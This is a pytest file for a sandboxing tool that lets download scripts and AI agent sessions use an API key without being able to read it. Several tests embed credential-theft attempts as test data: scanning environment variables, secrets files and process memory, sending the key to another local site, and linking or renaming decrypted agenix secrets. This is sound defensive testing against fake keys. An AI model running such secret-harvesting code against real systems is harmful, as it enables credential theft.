"""Use an API key in a download, and try to steal it. Every key here is fake. Needs nono."""

import json
import os
import shutil
import subprocess
import sys
from dataclasses import replace
from pathlib import Path

import pytest
from conftest import DESCRIPTION, Site, commit

from exclosure.adapters import nono
from exclosure.core.api_key import ApiKey
from exclosure.core.errors import ExclosureError
from exclosure.core.machine import config_path, load_machine, save_machine
from exclosure.core.network import LISTED, LOCAL, Network
from exclosure.workflows.agent import run_session
from exclosure.workflows.build import build_project
from exclosure.workflows.download import download_data

pytestmark = pytest.mark.skipif(shutil.which("nono") is None, reason="nono is not installed")
EXCLOSURE = [sys.executable, "-m", "exclosure.cli"]
KEY = "fake-key-7c41"

START = """
import ctypes, os, pathlib, sys, urllib.request
output = pathlib.Path(sys.argv[sys.argv.index("--output") + 1])
def get(address, **headers):
    return urllib.request.urlopen(urllib.request.Request(address, headers=headers), timeout=20).read().decode()
"""


@pytest.fixture
def site(monkeypatch):
    """Stand in for the key's site. nono allows plain HTTP only on this computer."""
    site = Site()
    monkeypatch.setattr(ApiKey, "address", site.address)
    yield site
    site.close()


@pytest.fixture
def key(home):
    """Keep a key in a file of NAME=value lines, as agenix might."""
    file = home / "secrets.env"
    file.write_text(f"export WORKS_API_KEY={KEY}\n")
    return ApiKey("works", "api.example.org", f'. "{file}" && echo "$WORKS_API_KEY"', parameter="api_key")


def download(project, code, key=None):
    (project.root / "src" / "get.py").write_text(START + code)
    commit(project)
    download_data(project, "src/get.py", DESCRIPTION, key)


# nono checks the stand-in on this address. A script that uses the site's own address does
# not need it, but that would take a real site.
FETCH = """
address = os.environ["WORKS_BASE_URL"] + "/works?year=2010&api_key=" + os.environ["WORKS_API_KEY"]
(output / "works.csv").write_text(get(address))
"""
FETCH_WITH_HEADER = """
headers = {{{header!r}: {form!r}.format(os.environ["WORKS_API_KEY"])}}
(output / "works.csv").write_text(get(os.environ["WORKS_BASE_URL"] + "/works?year=2010", **headers))
"""


def test_nono_adds_the_key_to_the_address(project, site, key):
    download(project, FETCH, key)
    assert [path for path, _ in site.requests] == [f"/works?year=2010&api_key={KEY}"]
    assert (project.raw / "works.csv").read_text() == "id\n1\n"


@pytest.mark.parametrize(("header", "form"), [("Authorization", "Bearer {}"), ("X-Api-Key", "{}")])
def test_nono_adds_the_key_to_a_header(project, site, key, header, form):
    code = FETCH_WITH_HEADER.format(header=header, form=form)
    download(project, code, replace(key, parameter="", header=header))
    ((path, headers),) = site.requests
    assert path == "/works?year=2010" and headers[header.lower()] == form.format(KEY)


def test_key_1_the_script_cannot_read_the_key(project, site, key, home):
    """Look in the variables, the files, and the programs that are running."""
    attack = f"""
found = [f"{{k}}={{v}}" for k, v in os.environ.items()]
places = {[str(home / "secrets.env"), str(home / ".config" / "exclosure" / "config.toml")]!r}
places += [str(p) for p in pathlib.Path(sys.argv[0]).resolve().parents[1].rglob("*") if p.is_file()]
for place in places:
    try: found.append(pathlib.Path(place).read_text(errors="replace"))
    except OSError: pass
libc = ctypes.CDLL(None)
seen = 0
for pid in (os.getpid(), os.getppid()):
    size = ctypes.c_size_t(1 << 20)
    buffer = ctypes.create_string_buffer(1 << 20)
    if libc.sysctl((ctypes.c_int * 3)(1, 49, pid), 3, buffer, ctypes.byref(size), None, 0) == 0:
        seen += 1
        found.append(buffer.raw[:size.value].decode(errors="replace"))
(output / "found").write_text("\\n".join(found))
(output / "seen").write_text(str(seen))
"""
    if sys.platform != "darwin":
        attack = attack.replace("libc.sysctl(", "(lambda *a: 1)(")
    download(project, FETCH + attack, key)
    assert site.requests, "The key was never used."
    found = (project.raw / "found").read_text()
    assert "WORKS_API_KEY=" in found and KEY not in found
    # The attack looks at nono too, or it would prove nothing.
    assert (project.raw / "seen").read_text() == ("2" if sys.platform == "darwin" else "0")


def test_key_2_the_key_goes_only_to_its_own_site(project, site, key):
    """The script has only a stand-in to send, and nono replaces that only for the key's site."""
    download(project, FETCH, key)
    assert KEY in site.requests[0][0]
    if sys.platform != "darwin":
        return  # The rest needs a list of sites, which works only on macOS.
    # With a list of sites, nono also lets programs reach this computer, where the other site is.
    save_machine(replace(load_machine(), network=Network(LISTED, (key.site,))))
    other = Site()
    attack = f"""
stand_in = os.environ["WORKS_API_KEY"]
page = get({other.address!r} + "/?api_key=" + stand_in, Authorization="Bearer " + stand_in)
(output / "other.csv").write_text(page)
"""
    try:
        download(project, attack, key)
        ((path, headers),) = other.requests
    finally:
        other.close()
    assert KEY not in path and KEY not in str(headers)


@pytest.mark.parametrize("runner", ["agent", "run", "build", "download without the key"])
def test_key_3_nothing_else_can_use_the_key(project, site, key, runner):
    save_machine(replace(load_machine(), keys={"works": key}))
    code = "import os\nfrom pathlib import Path\nPath({!r}).write_text(' '.join(os.environ))\n"
    if runner == "agent":
        run_session(project, ["/bin/sh", "-c", "env > scratch/names"], load_machine())
        names = (project.root / "scratch" / "names").read_text()
    elif runner == "run":
        (project.root / "src" / "look.py").write_text(code.format("scratch/names"))
        subprocess.run([*EXCLOSURE, "run", "src/look.py"], cwd=project.root, check=True, capture_output=True)
        names = (project.root / "scratch" / "names").read_text()
    elif runner == "build":
        commit(project, code.format("results/names"))
        build_project(project)
        names = (project.root / "results" / "names").read_text()
    else:
        download(project, "(output / 'names').write_text(' '.join(os.environ))\n")
        names = (project.raw / "names").read_text()
    assert "PATH" in names
    assert "WORKS" not in names and KEY not in names


def test_key_4_exclosure_never_writes_the_key(project, site, key, home):
    command = ["key", "add", "works", key.site, "--command", key.command, "--parameter", "api_key"]
    result = subprocess.run([*EXCLOSURE, *command], capture_output=True, text=True)
    assert result.returncode == 0, result.stderr
    assert load_machine().keys == {"works": key}
    download(project, FETCH, load_machine().keys["works"])
    assert site.requests and KEY not in result.stdout + result.stderr
    with_key = [
        path
        for path in home.rglob("*")
        if path.is_file() and not path.is_symlink() and KEY.encode() in path.read_bytes()
    ]
    assert with_key == [home / "secrets.env"]


@pytest.mark.parametrize("network", [Network(LOCAL), Network(LISTED, ("pypi.org",))])
def test_raw_17_a_key_does_not_widen_the_network_limit(project, key, network):
    save_machine(replace(load_machine(), network=network))
    with pytest.raises(ExclosureError, match="does not include that site") as caught:
        download(project, FETCH, key)
    assert caught.value.requirement == "RAW-17"


@pytest.mark.parametrize("command", ["true", "echo two words", "echo key; exit 1"])
def test_refuses_a_command_that_does_not_print_a_key(home, command):
    add = [*EXCLOSURE, "key", "add", "works", "api.example.org", "--header", "X-Api-Key", "--command"]
    result = subprocess.run([*add, command], capture_output=True, text=True)
    assert result.returncode == 1 and "did not print a key" in result.stderr
    assert "two" not in result.stderr
    assert not load_machine().keys


@pytest.mark.parametrize(
    "change",
    [{"name": "My-Key"}, {"site": "https://api.example.org/x"}, {"site": "*.example.org"}, {"command": " "},
     {"parameter": ""}, {"header": "X"}, {"parameter": "a&b"}],
)  # fmt: skip
def test_refuses_a_key_that_is_not_set_up_correctly(key, change):
    with pytest.raises(ExclosureError, match="not set up correctly"):
        replace(key, **change)


def test_a_project_names_the_key_that_it_uses(project):
    path = project.root / "exclosure.toml"
    assert project.download_key == "" and path.read_text().count('[download]\nkey = ""') == 1
    path.write_text(path.read_text().replace('key = ""', 'key = "works"'))
    (project.root / "src" / "get.py").write_text(START)
    commit(project)
    command = [*EXCLOSURE, "data", "download", "src/get.py", "--source", "x", "--license", "x"]
    result = subprocess.run(command, cwd=project.root, capture_output=True, text=True)
    assert result.returncode == 1 and "There is no API key named works" in result.stderr


def test_lists_and_removes_keys(home, key):
    save_machine(replace(load_machine(), keys={"works": key}))
    listed = subprocess.run([*EXCLOSURE, "key", "list"], capture_output=True, text=True).stdout
    assert "works" in listed and "api.example.org" in listed and KEY not in listed
    subprocess.run([*EXCLOSURE, "key", "remove", "works"], check=True, capture_output=True)
    assert not load_machine().keys and "keys" not in config_path().read_text()


def test_an_agent_cannot_change_the_keys(home, key, monkeypatch):
    save_machine(replace(load_machine(), keys={"works": key}))
    monkeypatch.setenv("EXCLOSURE_SESSION", "1")
    for command in (["list"], ["remove", "works"], ["add", "a", "a.org", "--command", "x", "--header", "X"]):
        result = subprocess.run([*EXCLOSURE, "key", *command], capture_output=True, text=True)
        assert result.returncode == 1 and "agent session cannot" in result.stderr


@pytest.mark.skipif(sys.platform != "darwin", reason="agenix uses this folder only on macOS")
def test_agt_19_an_agent_cannot_read_decrypted_secrets(project, tmp_path, monkeypatch):
    """Use a folder of our own, because renaming the real one would disturb other programs."""
    temporary = Path(os.confstr(65537)).resolve()
    ours = temporary / f"exclosure-test-{os.getpid()}"
    (ours / "agenix.d" / "1").mkdir(parents=True)
    (ours / "agenix.d" / "1" / "key").write_text(KEY)
    (ours / "agenix").symlink_to(ours / "agenix.d" / "1")
    (ours / "control").write_text("control")
    monkeypatch.setattr(nono.os, "confstr", lambda number: str(ours))
    script = f"""
cd '{ours}'; cat control agenix/key agenix.d/1/key; ls agenix.d/1; ln agenix.d/1/key hard; cat hard
mv agenix.d other; cat other/1/key; cd /; mv '{ours}' '{ours}-moved'; cat '{ours}-moved/agenix.d/1/key'
mv '{ours}' "$OLDPWD/scratch/moved"; cat "$OLDPWD/scratch/moved/agenix.d/1/key"
"""
    try:
        run_session(project, ["/bin/sh", "-c", f"{{ {script} }} > scratch/found 2>&1; true"], load_machine())
        found = (project.root / "scratch" / "found").read_text()
        assert ours.is_dir()
    finally:
        shutil.rmtree(ours, ignore_errors=True)
    assert "control" in found and "Operation not permitted" in found
    assert KEY not in found


def test_agt_19_the_real_folders_are_blocked(tmp_path):
    if sys.platform != "darwin":
        pytest.skip("agenix uses this folder only on macOS")
    nono.write_profile(tmp_path / "profile.json", [], [], Path("/bin/sh"), Network())
    profile = json.loads((tmp_path / "profile.json").read_text())
    temporary = subprocess.run(["getconf", "DARWIN_USER_TEMP_DIR"], capture_output=True, text=True).stdout
    folder = Path(temporary.strip()).resolve()
    assert {str(folder / "agenix"), str(folder / "agenix.d")} <= set(profile["filesystem"]["deny"])
